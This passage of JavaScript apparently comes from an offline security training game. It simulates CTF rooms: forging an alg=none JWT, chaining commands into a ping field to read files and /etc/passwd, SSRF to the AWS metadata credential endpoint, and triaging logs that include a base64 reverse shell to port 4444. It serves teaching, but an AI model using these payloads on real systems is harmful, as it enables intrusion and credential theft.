        if (String(parsed.h.alg || "").toLowerCase() !== "none") { out.innerHTML = "<div class='bs-p4-msg bad'>401 Unauthorized: Signature verification failed for alg=" + escHtml(parsed.h.alg) + ".</div>"; return; }
        if (parsed.sig !== "") { out.innerHTML = "<div class='bs-p4-msg bad'>401 Unauthorized: Unsecured JWT must have an empty signature after the second dot.</div>"; return; }
        if (String(parsed.p.role || "").toLowerCase() !== "admin" && parsed.p.isAdmin !== true) { out.innerHTML = "<div class='bs-p4-msg bad'>403 Forbidden: Token accepted, but role is not admin.</div>"; return; }
        var fl = makeFlag("jwt_alg_none_forged");
        markRoomSolved(m.id, m.xp, {
          steps: "1. Decoded HS256 JWT header and payload.\n2. Changed alg to none and role to admin.\n3. Stripped signature keeping trailing dot and hit /api/admin.",
          payload: parsed.tok
        });
        out.innerHTML = "<div class='bs-p4-msg ok'>200 OK! Admin claim accepted without signature. Flag: <strong>" + escHtml(fl) + "</strong></div>";
        renderRoomCards("WEB", "bs-p4-web-grid");
      };
      renderWriteupBar(m, ws);
      return;
    }

    if (m.id === "w3_cmdi") {
      ws.innerHTML = hdr +
        "<div class='bs-p4-row'>" +
          "<label class='bs-p4-muted'>GET /ping?ip=</label>" +
          "<input id='p4-w3-ip' class='bs-p4-inp' value='127.0.0.1' style='width:250px;' />" +
          "<button type='button' class='bs-p4-btn em' id='p4-w3-run'>EXECUTE PING</button>" +
          "<button type='button' class='bs-p4-btn gd' id='p4-w3-hint'>HINT</button>" +
        "</div>" +
        "<div class='bs-p4-term' id='p4-w3-term'>$ awaiting input...</div><div id='p4-w3-out'></div>";
      document.getElementById("p4-w3-hint").onclick = function () {
        document.getElementById("p4-w3-out").innerHTML = "<div class='bs-p4-msg hint'>Chain another Linux command using ; or && or |, e.g. 127.0.0.1; ls then cat the secret file.</div>";
      };
      document.getElementById("p4-w3-run").onclick = function () {
        var inp = document.getElementById("p4-w3-ip").value.trim();
        var term = document.getElementById("p4-w3-term");
        var out = document.getElementById("p4-w3-out");
        var split = /[;|]|&&|\|\|/.exec(inp);
        var host = split ? inp.slice(0, split.index).trim() : inp;
        var extra = split ? inp.slice(split.index + split[0].length).trim() : "";
        var res = "$ ping -c 1 " + inp + "\nPING " + (host || "127.0.0.1") + ": 64 bytes icmp_seq=1 ttl=64 time=0.04 ms\n1 packets transmitted, 1 received, 0% packet loss\n";
        if (extra) {
          var el = extra.toLowerCase();
          if (/^ls(\s+-la|\s+-a|\s+-l)?$/.test(el)) res += "\napp.py\nflag_secret.txt\nping.log\n";
          else if (el === "id") res += "\nuid=33(www-data) gid=33(www-data) groups=33(www-data)\n";
          else if (el === "whoami") res += "\nwww-data\n";
          else if (el === "pwd") res += "\n/var/www/pingtool\n";
          else if (el === "uname -a") res += "\nLinux bs-web01 6.1.0 x86_64 GNU/Linux\n";
          else if (/cat\s+\/etc\/passwd/.test(el)) res += "\nroot:x:0:0:root:/root:/bin/bash\nwww-data:x:33:33::/var/www:/usr/sbin/nologin\n";
          else if (/cat\s+flag_secret\.txt/.test(el)) {
            var fl = makeFlag("cmdi_ping_chained");
            res += "\n" + fl + "\n";
            markRoomSolved(m.id, m.xp, {
              steps: "1. Tested /ping?ip=127.0.0.1; ls to discover flag_secret.txt.\n2. Executed cat flag_secret.txt via command chaining.",
              payload: "/ping?ip=" + inp
            });
            out.innerHTML = "<div class='bs-p4-msg ok'>Flag extracted! <strong>" + escHtml(fl) + "</strong></div>";
            renderRoomCards("WEB", "bs-p4-web-grid");
          } else {
            res += "\nsh: simulated sandbox supports ls, ls -la, id, whoami, pwd, uname -a, cat flag_secret.txt\n";
          }
        }
        term.textContent = res;
      };
      renderWriteupBar(m, ws);
      return;
    }

    ws.innerHTML = hdr +
      "<div class='bs-p4-row'>" +
        "<label class='bs-p4-muted'>GET /fetch?url=</label>" +
        "<input id='p4-w4-url' class='bs-p4-inp' value='http://127.0.0.1/admin' style='width:340px;' />" +
        "<button type='button' class='bs-p4-btn em' id='p4-w4-go'>FETCH URL</button>" +
        "<button type='button' class='bs-p4-btn gd' id='p4-w4-hint'>HINT</button>" +
      "</div>" +
      "<div class='bs-p4-term' id='p4-w4-term'>Blocked by filter: localhost, 127.0.0.1</div><div id='p4-w4-out'></div>";
    document.getElementById("p4-w4-hint").onclick = function () {
      document.getElementById("p4-w4-out").innerHTML = "<div class='bs-p4-msg hint'>Walk AWS IMDSv1: start at http://169.254.169.254/latest/meta-data/ then follow iam/security-credentials/ and the role name.</div>";
    };
    document.getElementById("p4-w4-go").onclick = function () {
      var u = document.getElementById("p4-w4-url").value.trim();
      var low = u.toLowerCase();
      var term = document.getElementById("p4-w4-term");
      var out = document.getElementById("p4-w4-out");
      if (/localhost|127\.0\.0\.1/.test(low)) { term.textContent = "403 Blocked: Loopback host denied by blacklist."; return; }
      if (/^http:\/\/169\.254\.169\.254\/?$/.test(low)) term.textContent = "1.0\n2021-07-15\nlatest";
      else if (/^http:\/\/169\.254\.169\.254\/latest\/?$/.test(low)) term.textContent = "meta-data/\nuser-data";
      else if (/^http:\/\/169\.254\.169\.254\/latest\/meta-data\/?$/.test(low)) term.textContent = "ami-id\nhostname\niam/\ninstance-id\nlocal-ipv4";
      else if (/^http:\/\/169\.254\.169\.254\/latest\/meta-data\/iam\/?$/.test(low)) term.textContent = "info\nsecurity-credentials/";
      else if (/^http:\/\/169\.254\.169\.254\/latest\/meta-data\/iam\/security-credentials\/?$/.test(low)) term.textContent = "bs-ec2-role";
      else if (/^http:\/\/169\.254\.169\.254\/latest\/meta-data\/iam\/security-credentials\/bs-ec2-role\/?$/.test(low)) {
        var fl = makeFlag("ssrf_imds_169_254");
        term.textContent = "{\n  \"Code\": \"Success\",\n  \"Type\": \"AWS-HMAC\",\n  \"AccessKeyId\": \"ASIAIOSFODNN7EXAMPLE\",\n  \"SecretAccessKey\": \"wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLE\",\n  \"Note\": \"" + fl + "\"\n}";
        markRoomSolved(m.id, m.xp, {
          steps: "1. Bypassed localhost filter using cloud link-local IP 169.254.169.254.\n2. Enumerated /latest/meta-data/iam/security-credentials/.\n3. Retrieved temporary IAM credentials for bs-ec2-role.",
          payload: "GET /fetch?url=" + u
        });
        out.innerHTML = "<div class='bs-p4-msg ok'>IMDSv1 credentials exposed! Flag: <strong>" + escHtml(fl) + "</strong></div>";
        renderRoomCards("WEB", "bs-p4-web-grid");
      } else {
        term.textContent = "404 Not Found in offline IMDS simulator. Try http://169.254.169.254/latest/meta-data/";
      }
    };
    renderWriteupBar(m, ws);
  }

  var pickedCronIdx = -1;
  function renderSocPane() {
    if (!activeRoomId || activeRoomId.charAt(0) !== "s") activeRoomId = "s1_dns";
    renderRoomCards("SOC", "bs-p4-soc-grid");
    var ws = document.getElementById("bs-p4-soc-ws");
    if (!ws) return;
    var m = getRoomMeta(activeRoomId);
    var done = state.solved[m.id];
    var hdr = "<div class='bs-p4-row' style='justify-content:space-between;margin-top:0;'>" +
      "<strong style='color:#fff;font-size:13px;'>" + escHtml(m.title) + " (" + m.xp + " XP)</strong>" +
      "<span class='bs-p4-badge " + (done ? "OK" : m.diff) + "'>" + (done ? "COMPLETE" : m.diff) + "</span></div>" +
      "<div class='bs-p4-muted' style='margin-bottom:8px;'>" + escHtml(m.obj) + "</div>";

    if (m.id === "s1_dns") {
      var rows = [
        ["00:01:00", "10.0.4.22", "upd-cdn-sync.net", "TXT"],
        ["00:01:14", "10.0.4.15", "docs.github.com", "A"],
        ["00:01:49", "10.0.4.9", "fonts.gstatic.com", "AAAA"],
        ["00:02:00", "10.0.4.22", "upd-cdn-sync.net", "TXT"],
        ["00:02:37", "10.0.4.15", "api.github.com", "A"],
        ["00:03:00", "10.0.4.22", "upd-cdn-sync.net", "TXT"],
        ["00:03:19", "10.0.4.9", "news.bbc.co.uk", "A"],
        ["00:04:00", "10.0.4.22", "upd-cdn-sync.net", "TXT"],
        ["00:04:42", "10.0.4.15", "pypi.org", "A"],
        ["00:05:00", "10.0.4.22", "upd-cdn-sync.net", "TXT"]
      ];
      var trs = rows.map(function (r) { return "<tr><td>" + r[0] + "</td><td>" + r[1] + "</td><td>" + r[2] + "</td><td>" + r[3] + "</td></tr>"; }).join("");
      ws.innerHTML = hdr +
        "<table class='bs-p4-table'><thead><tr><th>Timestamp</th><th>Src IP</th><th>Query</th><th>Type</th></tr></thead><tbody>" + trs + "</tbody></table>" +
        "<div class='bs-p4-row'>" +
          "<input id='p4-s1-ip' class='bs-p4-inp' placeholder='Src IP (e.g. 10.0.4.x)' style='width:150px;' />" +
          "<input id='p4-s1-dom' class='bs-p4-inp' placeholder='C2 Domain' style='width:180px;' />" +
          "<input id='p4-s1-int' class='bs-p4-inp' placeholder='Interval (sec)' style='width:110px;' />" +
          "<button type='button' class='bs-p4-btn em' id='p4-s1-chk'>SUBMIT TRIAGE</button>" +
          "<button type='button' class='bs-p4-btn gd' id='p4-s1-hint'>HINT</button>" +
        "</div><div id='p4-s1-out'></div>";
      document.getElementById("p4-s1-hint").onclick = function () {
        document.getElementById("p4-s1-out").innerHTML = "<div class='bs-p4-msg hint'>Look at the exact timestamps of repeated TXT queries coming from one single host.</div>";
      };
      document.getElementById("p4-s1-chk").onclick = function () {
        var ip = document.getElementById("p4-s1-ip").value.trim();
        var dom = document.getElementById("p4-s1-dom").value.trim().toLowerCase();
        var sec = document.getElementById("p4-s1-int").value.trim();
        var out = document.getElementById("p4-s1-out");
        if (ip === "10.0.4.22" && dom === "upd-cdn-sync.net" && sec === "60") {
          var fl = makeFlag("soc_dns_beacon_60s");
          markRoomSolved(m.id, m.xp, {
            steps: "1. Filtered DNS logs for repeated TXT queries.\n2. Measured exact 60-second check-in interval from 10.0.4.22 to upd-cdn-sync.net.",
            payload: "src=10.0.4.22 | domain=upd-cdn-sync.net | interval=60s | qtype=TXT"
          });
          out.innerHTML = "<div class='bs-p4-msg ok'>Beacon confirmed! Flag: <strong>" + escHtml(fl) + "</strong></div>";
          renderRoomCards("SOC", "bs-p4-soc-grid");
        } else {
          out.innerHTML = "<div class='bs-p4-msg bad'>Mismatch. Check the exact IP, domain name, and gap in seconds between 00:01:00 and 00:02:00.</div>";
        }
      };
      renderWriteupBar(m, ws);
      return;
    }

    if (m.id === "s2_kerb") {
      ws.innerHTML = hdr +
        "<div class='bs-p4-term'>[Event 4769] User=a.raza   IP=10.0.2.14  SPN=HTTP/intranet.corp.local        Enc=0x12 (AES256) Opt=0x40810000 Status=0x0\n" +
        "[Event 4768] User=j.khan   IP=10.0.2.41  Service=krbtgt                    Enc=0x12 (AES256) Status=0x0\n" +
        "[Event 4769] User=j.khan   IP=10.0.2.41  SPN=MSSQLSvc/db01.corp.local:1433 Enc=0x17 (RC4)    Opt=0x40810000 Status=0x0\n" +
        "[Event 4769] User=s.ahmed  IP=10.0.2.19  SPN=cifs/files01.corp.local         Enc=0x12 (AES256) Opt=0x40810000 Status=0x0</div>" +
        "<div class='bs-p4-row'>" +
          "<input id='p4-s2-eid' class='bs-p4-inp' placeholder='Event ID' style='width:95px;' />" +
          "<input id='p4-s2-enc' class='bs-p4-inp' placeholder='Enc Hex (0x..)' style='width:120px;' />" +
          "<input id='p4-s2-usr' class='bs-p4-inp' placeholder='Account' style='width:110px;' />" +
          "<input id='p4-s2-spn' class='bs-p4-inp' placeholder='Target SPN' style='width:225px;' />" +
          "<button type='button' class='bs-p4-btn em' id='p4-s2-chk'>SUBMIT TRIAGE</button>" +
          "<button type='button' class='bs-p4-btn gd' id='p4-s2-hint'>HINT</button>" +
        "</div><div id='p4-s2-out'></div>";
      document.getElementById("p4-s2-hint").onclick = function () {
        document.getElementById("p4-s2-out").innerHTML = "<div class='bs-p4-msg hint'>Kerberoasting requests TGS tickets (4769) encrypted with legacy RC4 (0x17) so attackers can crack service passwords offline.</div>";
      };
      document.getElementById("p4-s2-chk").onclick = function () {
        var eid = document.getElementById("p4-s2-eid").value.trim();
        var enc = document.getElementById("p4-s2-enc").value.trim().toLowerCase();
        var usr = document.getElementById("p4-s2-usr").value.trim().toLowerCase();
        var spn = document.getElementById("p4-s2-spn").value.trim().toLowerCase();
        var out = document.getElementById("p4-s2-out");
        if (eid === "4769" && enc === "0x17" && usr === "j.khan" && spn.indexOf("db01.corp.local") >= 0) {
          var fl = makeFlag("soc_kerb_4769_rc4");
          markRoomSolved(m.id, m.xp, {
            steps: "1. Reviewed Kerberos ticket events ignoring normal AES256 (0x12) traffic.\n2. Isolated Event ID 4769 with RC4 (0x17) issued to j.khan for MSSQLSvc/db01.corp.local:1433.",
            payload: "EventID=4769 | Enc=0x17 | User=j.khan | SPN=MSSQLSvc/db01.corp.local:1433"
          });
          out.innerHTML = "<div class='bs-p4-msg ok'>Kerberoasting triage verified! Flag: <strong>" + escHtml(fl) + "</strong></div>";
          renderRoomCards("SOC", "bs-p4-soc-grid");
        } else {
          out.innerHTML = "<div class='bs-p4-msg bad'>Not quite. Match the Event ID, RC4 hex code, requesting user, and MSSQLSvc SPN.</div>";
        }
      };
      renderWriteupBar(m, ws);
      return;
    }

    if (m.id === "s3_cron") {
      var crons = [
        "17 * * * * root cd / && run-parts --report /etc/cron.hourly",
        "25 6 * * * root test -x /usr/sbin/anacron || ( cd / && run-parts /etc/cron.daily )",
        "0 3 * * * root /usr/bin/certbot renew --quiet",
        "*/5 * * * * root /tmp/.cache/.sync_sh >/dev/null 2>&1",
        "0 4 * * 0 root /sbin/fstrim /",
        "30 2 * * * root /usr/local/bin/nightly_backup.sh"
      ];
      var cHtml = crons.map(function (c, i) {
        return "<div class='bs-p4-cron" + (pickedCronIdx === i ? " pick" : "") + "' data-p4-cron='" + i + "'>" + escHtml(c) + "</div>";
      }).join("");
      ws.innerHTML = hdr + "<div class='bs-p4-muted'>Click the suspicious crontab entry and select its run schedule:</div>" +
        cHtml +
        "<div class='bs-p4-row'>" +
          "<select id='p4-s3-freq' class='bs-p4-sel'><option value=''>Select schedule...</option><option value='hourly'>Every hour</option><option value='5min'>Every 5 minutes</option><option value='daily'>Daily at 3 AM</option><option value='weekly'>Weekly on Sunday</option></select>" +
          "<button type='button' class='bs-p4-btn em' id='p4-s3-chk'>FLAG ENTRY</button>" +
        "</div><div id='p4-s3-out'></div>";
      var cEls = ws.querySelectorAll("[data-p4-cron]");
      for (var ci = 0; ci < cEls.length; ci++) {
        cEls[ci].onclick = function () { pickedCronIdx = parseInt(this.getAttribute("data-p4-cron"), 10); renderSocPane(); };
      }
      document.getElementById("p4-s3-chk").onclick = function () {
        var freq = document.getElementById("p4-s3-freq").value;
        var out = document.getElementById("p4-s3-out");
        if (pickedCronIdx === 3 && freq === "5min") {
          var fl = makeFlag("soc_cron_tmp_persist");
          markRoomSolved(m.id, m.xp, {
            steps: "1. Audited system crontab for unexpected paths and silenced stdout/stderr.\n2. Identified */5 root job executing hidden file /tmp/.cache/.sync_sh.",
            payload: crons[3]
          });
          out.innerHTML = "<div class='bs-p4-msg ok'>Persistence identified! Flag: <strong>" + escHtml(fl) + "</strong></div>";
          renderRoomCards("SOC", "bs-p4-soc-grid");
        } else {
          out.innerHTML = "<div class='bs-p4-msg bad'>Check which job executes a hidden dotfile inside /tmp and verify what */5 means.</div>";
        }
      };
      renderWriteupBar(m, ws);
      return;
    }

    ws.innerHTML = hdr +
      "<div class='bs-p4-term'>auditd alert [SYSCALL execve]:\nuser=www-data cmd=\"echo " + escHtml(REV_SHELL_B64) + " | base64 -d | bash\"</div>" +
      "<div class='bs-p4-row'>" +
        "<button type='button' class='bs-p4-btn' id='p4-s4-dec'>DECODE BASE64 INLINE</button>" +
        "<input id='p4-s4-ip' class='bs-p4-inp' placeholder='Attacker IP' style='width:160px;' />" +
        "<input id='p4-s4-port' class='bs-p4-inp' placeholder='Port' style='width:95px;' />" +
        "<button type='button' class='bs-p4-btn em' id='p4-s4-chk'>SUBMIT TRIAGE</button>" +
      "</div>" +
      "<div id='p4-s4-dbox' class='bs-p4-term' style='display:none;'></div><div id='p4-s4-out'></div>";
    document.getElementById("p4-s4-dec").onclick = function () {
      var db = document.getElementById("p4-s4-dbox");
      db.style.display = "block";
      db.textContent = "Decoded payload:\n" + atob(REV_SHELL_B64);
    };
    document.getElementById("p4-s4-chk").onclick = function () {
      var ip = document.getElementById("p4-s4-ip").value.trim();
      var port = document.getElementById("p4-s4-port").value.trim();
      var out = document.getElementById("p4-s4-out");
      if (ip === "198.51.100.77" && port === "4444") {
        var fl = makeFlag("soc_b64_revshell_4444");
        markRoomSolved(m.id, m.xp, {
          steps: "1. Spotted base64 -d piped to bash in auditd execve alert.\n2. Decoded payload to reveal /dev/tcp reverse shell to 198.51.100.77:4444.",
          payload: REV_SHELL_PLAIN
        });
        out.innerHTML = "<div class='bs-p4-msg ok'>Reverse shell triaged! Flag: <strong>" + escHtml(fl) + "</strong></div>";
        renderRoomCards("SOC", "bs-p4-soc-grid");
      } else {
        out.innerHTML = "<div class='bs-p4-msg bad'>Decode the Base64 string and copy the exact IP and port after /dev/tcp/.</div>";
      }
    };
    renderWriteupBar(m, ws);
  }

  function startBossTimer() {
    clearInterval(bossTick);
    state.boss.started = true;
    state.boss.running = true;
    saveState();
    bossTick = setInterval(function () {
      if (!state.boss.running || state.boss.complete) { clearInterval(bossTick); return; }
      if (state.boss.remaining > 0) state.boss.remaining--;
      else state.boss.running = false;
      saveState();
      var cl = document.getElementById("bs-p4-boss-clk");
      if (cl) cl.textContent = fmtClock(state.boss.remaining);
      if (state.boss.remaining <= 0) { clearInterval(bossTick); renderBossPane(); }
    }, 1000);
  }

  function renderBossPane() {
    var host = document.getElementById("bs-p4-boss-host");
    if (!host) return;
    var b = state.boss;
    var hintCount = Object.keys(b.hints).length;
    var penalty = hintCount * 25;

    var html = "<div class='bs-p4-row' style='justify-content:space-between;'>" +
      "<div><strong style='color:#fde68a;font-size:13px;'>OPERATION IRON LEDGER</strong> <span class='bs-p4-badge GOLD'>4-STAGE BOSS</span></div>" +
      "<div class='bs-p4-row' style='margin:0;'>" +
        "<span class='bs-p4-badge " + (b.remaining < 180 ? "HARD" : "MED") + "' id='bs-p4-boss-clk'>" + fmtClock(b.remaining) + "</span>" +
        "<span class='bs-p4-muted'>Hint penalty: -" + penalty + " XP</span>" +
        (!b.complete ? "<button type='button' class='bs-p4-btn em' id='p4-b-start'>" + (b.running ? "PAUSE" : (b.started ? "RESUME" : "START TIMER")) + "</button>" : "") +
        "<button type='button' class='bs-p4-btn cr' id='p4-b-rst'>RESET</button>" +
      "</div></div><div id='p4-b-msg' style='margin-bottom:8px;'></div>";

    if (b.complete) {
      html += "<div class='bs-p4-msg ok'><strong>MISSION COMPLETE!</strong> Final Score: <strong>" + b.score + " XP</strong> | Rank: <strong>" + b.rank + "</strong> | Time Left: <strong>" + fmtClock(b.remaining) + "</strong> | Hints Used: <strong>" + hintCount + "</strong></div>" +
        "<div class='bs-p4-row'><button type='button' class='bs-p4-btn em' id='p4-b-wcopy'>COPY BOSS WRITEUP (.md)</button><button type='button' class='bs-p4-btn' id='p4-b-wdl'>DOWNLOAD .md</button></div>";
    }

    var s1Cls = b.stage > 1 ? "done" : "open";
    var s2Cls = b.stage > 2 ? "done" : (b.stage === 2 ? "open" : "lock");
    var s3Cls = b.stage > 3 ? "done" : (b.stage === 3 ? "open" : "lock");
    var s4Cls = b.complete ? "done" : (b.stage === 4 ? "open" : "lock");

    html +=
      "<div class='bs-p4-stage " + s1Cls + "'><strong>Stage 1 // PCAP Leak</strong>" +
        "<div class='bs-p4-term'>Frame #41  TCP 10.0.1.9 -> 10.0.1.50:8080  GET /health HTTP/1.1\nFrame #42  HTTP/1.1 200 OK | X-Debug-Hint: next=/internal/ops/token | X-Frag: frag1=IRON</div>" +
        "<div class='bs-p4-row'><input id='p4-b-s1' class='bs-p4-inp' placeholder='Staged endpoint path' style='width:220px;' " + (b.stage > 1 ? "disabled value='/internal/ops/token'" : "") + " />" +
        "<button type='button' class='bs-p4-btn em' id='p4-b-s1b' " + (b.stage > 1 ? "disabled" : "") + ">VERIFY STAGE 1</button>" +
        "<button type='button' class='bs-p4-btn gd' id='p4-b-h1'>HINT (-25 XP)</button></div>" +
        (b.hints.s1 ? "<div class='bs-p4-msg hint'>Read the X-Debug-Hint header in Frame #42.</div>" : "") +
        (b.stage > 1 ? "<div class='bs-p4-msg ok'>Fragment 1 unlocked: <strong>IRON</strong></div>" : "") +
      "</div>" +
      "<div class='bs-p4-stage " + s2Cls + "'><strong>Stage 2 // Web Bypass (/internal/ops/token)</strong>" +
        "<div class='bs-p4-muted'>Target expects an admin claim. Forge an unsecured JWT (alg=none, role=admin, no signature):</div>" +
        "<div class='bs-p4-row'>" +
          "<input id='p4-b-s2a' class='bs-p4-inp' placeholder='alg value' style='width:110px;' " + (b.stage > 2 ? "disabled value='none'" : "") + " />" +
          "<input id='p4-b-s2r' class='bs-p4-inp' placeholder='role value' style='width:110px;' " + (b.stage > 2 ? "disabled value='admin'" : "") + " />" +
          "<label class='bs-p4-muted'><input type='checkbox' id='p4-b-s2s' " + (b.stage > 2 ? "disabled checked" : "") + " /> Empty signature</label>" +
          "<button type='button' class='bs-p4-btn em' id='p4-b-s2b' " + (b.stage > 2 ? "disabled" : "") + ">SEND JWT</button>" +
          "<button type='button' class='bs-p4-btn gd' id='p4-b-h2'>HINT (-25 XP)</button>" +
        "</div>" +
        (b.hints.s2 ? "<div class='bs-p4-msg hint'>Use alg=\"none\", role=\"admin\", and check Empty signature.</div>" : "") +
        (b.stage > 2 ? "<div class='bs-p4-msg ok'>Fragment 2 unlocked: <strong>LEDGER</strong> (retrieved vault_auth.c)</div>" : "") +
      "</div>" +
      "<div class='bs-p4-stage " + s3Cls + "'><strong>Stage 3 // Code Audit (vault_auth.c)</strong>" +
        "<div class='bs-p4-term'>6  char user[32], buf[32];\n7  gets(user);\n8  strcpy(buf, user);\n9  printf(buf);\n10 /* frag3 = 4769 */</div>" +
        "<div class='bs-p4-row'>" +
          "<select id='p4-b-s3fmt' class='bs-p4-sel' " + (b.stage > 3 ? "disabled" : "") + "><option value=''>Format string bug line...</option><option value='6'>Line 6</option><option value='7'>Line 7</option><option value='8'>Line 8</option><option value='9'>Line 9</option></select>" +
          "<select id='p4-b-s3fix' class='bs-p4-sel' " + (b.stage > 3 ? "disabled" : "") + "><option value=''>Safe replacement for gets(user)...</option><option value='scanf'>scanf(\"%s\", user);</option><option value='fgets'>fgets(user, sizeof(user), stdin);</option><option value='strcpy'>strcpy(user, stdin);</option></select>" +
          "<button type='button' class='bs-p4-btn em' id='p4-b-s3b' " + (b.stage > 3 ? "disabled" : "") + ">VERIFY PATCH</button>" +
          "<button type='button' class='bs-p4-btn gd' id='p4-b-h3'>HINT (-25 XP)</button>" +
        "</div>" +
        (b.hints.s3 ? "<div class='bs-p4-msg hint'>printf(buf) without \"%s\" is the format string bug (Line 9). Use fgets with sizeof(user).</div>" : "") +
        (b.stage > 3 ? "<div class='bs-p4-msg ok'>Fragment 3 unlocked: <strong>4769</strong></div>" : "") +
      "</div>" +
      "<div class='bs-p4-stage " + s4Cls + "'><strong>Stage 4 // Final Key Synthesis</strong>" +
        "<div class='bs-p4-muted'>Join frag1-frag2-frag3 with hyphens to complete the mission:</div>" +
        "<div class='bs-p4-row'>" +
          "<input id='p4-b-s4' class='bs-p4-inp' placeholder='FRAG1-FRAG2-FRAG3' style='width:220px;' " + (b.complete ? "disabled value='IRON-LEDGER-4769'" : "") + " />" +
          "<button type='button' class='bs-p4-btn em' id='p4-b-s4b' " + (b.complete ? "disabled" : "") + ">SUBMIT MISSION</button>" +
        "</div>" +
      "</div>";

    host.innerHTML = html;

    var startBtn = document.getElementById("p4-b-start");
    if (startBtn) startBtn.onclick = function () {
      if (b.running) { b.running = false; clearInterval(bossTick); saveState(); renderBossPane(); }
      else { startBossTimer(); renderBossPane(); }
    };
    document.getElementById("p4-b-rst").onclick = function () {
      if (this.getAttribute("data-arm") !== "1") { this.setAttribute("data-arm", "1"); this.textContent = "CONFIRM RESET"; return; }
      clearInterval(bossTick);
      state.boss = defaultState().boss;
      saveState(); renderBossPane();
    };
    if (b.complete) {
      document.getElementById("p4-b-wcopy").onclick = function () { copyText(buildBossWriteupMd(), this); };
      document.getElementById("p4-b-wdl").onclick = function () { downloadText("iron-ledger-boss-writeup.md", buildBossWriteupMd()); };
    }
    ["h1", "h2", "h3"].forEach(function (hk, idx) {
      var btn = document.getElementById("p4-b-" + hk);
      if (btn) btn.onclick = function () { state.boss.hints["s" + (idx + 1)] = true; saveState(); renderBossPane(); };
    });
    document.getElementById("p4-b-s1b").onclick = function () {
      var v = document.getElementById("p4-b-s1").value.trim().toLowerCase().replace(/^\/+/, "");
      if (v === "internal/ops/token") { if (!b.started) startBossTimer(); b.stage = 2; saveState(); renderBossPane(); }
      else document.getElementById("p4-b-msg").innerHTML = "<div class='bs-p4-msg bad'>Check X-Debug-Hint in Frame #42.</div>";
    };
    document.getElementById("p4-b-s2b").onclick = function () {
      var a = document.getElementById("p4-b-s2a").value.trim().toLowerCase();
      var r = document.getElementById("p4-b-s2r").value.trim().toLowerCase();
      var s = document.getElementById("p4-b-s2s").checked;
      if (a === "none" && r === "admin" && s) { b.stage = 3; saveState(); renderBossPane(); }
      else document.getElementById("p4-b-msg").innerHTML = "<div class='bs-p4-msg bad'>Verify alg=none, role=admin, and empty signature.</div>";
    };
    document.getElementById("p4-b-s3b").onclick = function () {
      var f1 = document.getElementById("p4-b-s3fmt").value;
      var f2 = document.getElementById("p4-b-s3fix").value;
      if (f1 === "9" && f2 === "fgets") { b.stage = 4; saveState(); renderBossPane(); }
      else document.getElementById("p4-b-msg").innerHTML = "<div class='bs-p4-msg bad'>Review line 9 (printf) and bounded C input (fgets).</div>";
    };
    document.getElementById("p4-b-s4b").onclick = function () {
      var k = document.getElementById("p4-b-s4").value.trim().toUpperCase();
      if (k === "IRON-LEDGER-4769") {
        clearInterval(bossTick);
        b.running = false;
        b.complete = true;
        var hc = Object.keys(b.hints).length;
        var bonus = Math.floor(b.remaining / 10);
        b.score = Math.max(100, 500 - hc * 25 + bonus);
        b.rank = b.score >= 520 ? "S" : (b.score >= 440 ? "A" : (b.score >= 340 ? "B" : "C"));
        markRoomSolved("boss_iron_ledger", b.score, { steps: "Completed all 4 stages of Operation Iron Ledger.", payload: k });
        renderBossPane();
      } else {
        document.getElementById("p4-b-msg").innerHTML = "<div class='bs-p4-msg bad'>Incorrect synthesis key. Join the 3 fragments with hyphens.</div>";
      }
    };
  }

  function validateCustomRoom(obj) {
    if (!obj || typeof obj !== "object") return "JSON must be an object.";
    var title = String(obj.title || "").trim().slice(0, 80);
    var cat = String(obj.category || "WEB").trim().toUpperCase();
    var diff = String(obj.difficulty || "MED").trim().toUpperCase();
    var xp = Math.max(50, Math.min(500, parseInt(obj.xp, 10) || 100));
    var objTxt = String(obj.objective || "").trim().slice(0, 500);
    var art = String(obj.artifact || "").slice(0, 4000);
    var hint = String(obj.hint || "").trim().slice(0, 300);
    var ans = String(obj.answer || "").trim().slice(0, 200);
    var mit = String(obj.mitigation || "").trim().slice(0, 500);
    if (!title || !objTxt || !ans) return "Required fields: title, objective, answer.";
    if (!/^(WEB|PCAP|SOC|AUDIT)$/.test(cat)) cat = "WEB";
    if (!/^(EASY|MED|HARD)$/.test(diff)) diff = "MED";
    return {
      room: {
        id: "cust_" + Date.now() + "_" + Math.floor(Math.random() * 999),
        title: title, category: cat, difficulty: diff, xp: xp,
        objective: objTxt, artifact: art, hint: hint, answer: ans, mitigation: mit
      }
    };
  }

  function renderBuilderPane() {
    var listEl = document.getElementById("bs-p4-cust-list");
    if (!listEl) return;
    if (!customRooms.length) {
      listEl.innerHTML = "<div class='bs-p4-muted'>No custom rooms yet. Create one above or import a standalone .json room file.</div>";
      return;
    }
    var html = "";
    for (var i = 0; i < customRooms.length; i++) {
      var r = customRooms[i];
      var done = !!state.solved[r.id];
      html += "<div class='bs-p4-stage " + (done ? "done" : "") + "'>" +
        "<div class='bs-p4-row' style='justify-content:space-between;margin-top:0;'>" +
          "<div><span class='bs-p4-badge " + (done ? "OK" : r.difficulty) + "'>" + (done ? "SOLVED" : r.difficulty) + "</span> <span class='bs-p4-badge MED'>" + escHtml(r.category) + "</span> <strong style='color:#fff;font-size:12px;'>" + escHtml(r.title) + " (" + r.xp + " XP)</strong></div>" +
          "<div class='bs-p4-row' style='margin:0;'>" +
            "<button type='button' class='bs-p4-btn' data-p4-cexp='" + i + "'>EXPORT .json</button>" +
            "<button type='button' class='bs-p4-btn' data-p4-cmd='" + i + "'>COPY .md</button>" +
            "<button type='button' class='bs-p4-btn cr' data-p4-cdel='" + i + "'>DEL</button>" +
          "</div></div>" +
        "<div class='bs-p4-muted'>" + escHtml(r.objective) + "</div>" +
        (r.artifact ? "<div class='bs-p4-term'>" + escHtml(r.artifact) + "</div>" : "") +
        "<div class='bs-p4-row'>" +
          "<input class='bs-p4-inp' id='p4-ca-" + i + "' placeholder='Enter answer / flag' style='width:220px;' />" +
          "<button type='button' class='bs-p4-btn em' data-p4-cchk='" + i + "'>CHECK</button>" +
          (r.hint ? "<button type='button' class='bs-p4-btn gd' data-p4-chnt='" + i + "'>HINT</button>" : "") +
        "</div><div id='p4-co-" + i + "'></div></div>";
    }
    listEl.innerHTML = html;

    var expB = listEl.querySelectorAll("[data-p4-cexp]");
    for (var e = 0; e < expB.length; e++) expB[e].onclick = function () {
      var r = customRooms[parseInt(this.getAttribute("data-p4-cexp"), 10)];
      downloadText(r.title.toLowerCase().replace(/[^a-z0-9]+/g, "-") + ".room.json", JSON.stringify(r, null, 2));
    };
    var mdB = listEl.querySelectorAll("[data-p4-cmd]");
